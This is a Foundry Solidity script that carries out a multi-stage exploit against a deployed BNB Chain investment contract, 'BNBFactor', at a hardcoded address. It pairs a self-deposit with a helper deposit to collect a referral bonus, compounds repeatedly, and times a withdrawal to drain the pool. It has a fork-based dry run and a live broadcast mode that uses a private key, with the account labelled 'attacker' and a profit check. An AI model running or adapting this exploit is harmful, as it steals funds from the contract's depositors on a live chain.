// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IBNBFactor {
    function invest(address referrer, uint8 plan) external payable;
    function compound() external;
    function withdraw() external;
    function started() external view returns (bool);
    function getContractBalance() external view returns (uint256);
    function getUserDividends(address) external view returns (uint256);
    function getUserReferralBonus(address) external view returns (uint256);
    function getUserAmountOfDeposits(address) external view returns (uint256);
    function getPlanInfo(uint8) external view returns (uint256 time, uint256 percent);
}
interface IERC20B { function balanceOf(address) external view returns (uint256); }

contract BnbFactorScript is Script {
    address constant FACTOR = 0xB91Ffc5a421D636D24654f3A68c12F62103CD364;
    uint256 constant PIN = 141291800;

    function run() external {
        uint256 dry = vm.envOr("DRY_RUN", uint256(1));
        if (dry == 1) { _simulate(); return; }
        require(block.chainid == 56, "ABORT: chain id != 56");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        require(pk != 0, "ABORT: PRIVATE_KEY unset");
        uint256 st = vm.envUint("STAGE");
        address attacker = vm.addr(pk);
        if (st == 1) {
            vm.startBroadcast(pk);
            IBNBFactor(FACTOR).invest{value: 0.01 ether}(address(0), 0);
            vm.stopBroadcast();
        } else if (st == 2) {
            address ref = vm.envAddress("REFERRER");
            require(ref != address(0), "ABORT: REFERRER unset");
            require(ref != attacker, "ABORT: REFERRER==helper");
            require(IBNBFactor(FACTOR).getUserAmountOfDeposits(ref) > 0, "ABORT: REFERRER has no deposit");
            vm.startBroadcast(pk);
            IBNBFactor(FACTOR).invest{value: 0.01 ether}(ref, 1);
            vm.stopBroadcast();
        } else if (st == 3) {
            vm.startBroadcast(pk);
            IBNBFactor(FACTOR).compound();
            vm.stopBroadcast();
        } else if (st == 4) {
            IBNBFactor f = IBNBFactor(FACTOR);
            uint256 div = f.getUserDividends(attacker);
            uint256 bonus = f.getUserReferralBonus(attacker);
            uint256 bal = FACTOR.balance;
            uint256 total = div + bonus;
            uint256 dev = (div * 40) / 1000;
            require(bonus > 0, "ABORT: referralBonus==0 (helper deposit required)");
            require(div > 0, "ABORT: div==0 (wait longer)");
            require(total + dev <= bal, "ABORT: total+devFee > pool; withdraw would revert (wait/tune)");
            console2.log("withdraw preflight div", div);
            console2.log("withdraw preflight bonus", bonus);
            console2.log("withdraw preflight devFee", dev);
            console2.log("withdraw preflight pool", bal);
            vm.startBroadcast(pk);
            f.withdraw();
            vm.stopBroadcast();
        } else {
            revert("ABORT: STAGE 1..4");
        }
    }

    function _simulate() internal {
        vm.createSelectFork(vm.envString("RPC_URL"), vm.envOr("FORK_BLOCK", PIN));
        IBNBFactor f = IBNBFactor(FACTOR);
        address attacker = address(0xBEEF);
        address helper = address(0xCAFE);
        uint256 poolBefore = FACTOR.balance;
        require(f.started(), "ABORT: not started");
        vm.deal(attacker, 0.01 ether);
        vm.prank(attacker); f.invest{value: 0.01 ether}(address(0), 0);
        vm.deal(helper, 0.01 ether);
        vm.prank(helper); f.invest{value: 0.01 ether}(attacker, 1);
        uint256 poolAfter = FACTOR.balance;
        uint256 t0 = block.timestamp;
        for (uint256 i; i < 65; i++) {
            vm.warp(block.timestamp + 3 days);
            vm.prank(attacker); f.compound();
        }
        uint256 bonus = f.getUserReferralBonus(attacker);
        uint256 tLast = block.timestamp;
        uint256 lo = 0; uint256 hi = 3 days;
        while (lo < hi) {
            uint256 mid = (lo + hi + 1) / 2;
            vm.warp(tLast + mid);
            uint256 d = f.getUserDividends(attacker);
            if (d + bonus + (d * 40) / 1000 <= poolAfter) lo = mid; else hi = mid - 1;
        }
        vm.warp(tLast + lo);
        uint256 div = f.getUserDividends(attacker);
        uint256 before = attacker.balance;
        vm.prank(attacker); f.withdraw();
        uint256 received = attacker.balance - before;
        uint256 net = received - 0.02 ether;
        console2.log("poolBefore", poolBefore);
        console2.log("poolAfterDeposits", poolAfter);
        console2.log("finalWaitSeconds", lo);
        console2.log("div", div);
        console2.log("bonus", bonus);
        console2.log("received", received);
        console2.log("net vs 0.02 BNB", net);
        console2.log("poolAfterWithdraw", FACTOR.balance);
        console2.log("elapsedDays x1e18", (block.timestamp - t0) * 1e18 / 1 days);
        require(net >= 0.058 ether, "ABORT: net below expectation");
        console2.log("DRY-RUN OK: BSC fork", vm.envOr("FORK_BLOCK", PIN));
    }
}
